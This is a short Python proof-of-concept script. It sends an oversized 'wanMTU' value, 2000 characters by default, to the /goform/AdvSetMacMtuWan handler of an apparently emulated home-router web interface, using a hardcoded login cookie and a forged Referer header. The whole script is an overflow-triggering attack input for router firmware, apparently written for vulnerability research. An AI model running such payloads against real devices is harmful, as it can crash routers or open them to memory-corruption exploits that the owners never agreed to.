import requests, sys
n = int(sys.argv[1]) if len(sys.argv) > 1 else 2000
data = {
 'SET': 'erger',
 'wanMTU': 'w'*n,
 'wanSpeed': '200', 'wanSpeed2': '300',
 'cloneType': 't', 'cloneType2': 'tt',
 'mac': '192.168.2.3', 'mac2': '192.168.3.4',
}
headers = {
 'Cookie': 'password=452b97084f53fd461f33687a27a21f4dpxatgb',
 'Referer': 'http://192.168.0.1/wan.asp',
 'User-Agent': 'Mozilla/5.0',
}
try:
    r = requests.post('http://127.0.0.1:8080/goform/AdvSetMacMtuWan', data=data, headers=headers, timeout=8)
    print('len', n, 'status', r.status_code, 'body', r.text[:200])
except Exception as e:
    print('len', n, type(e).__name__, e)
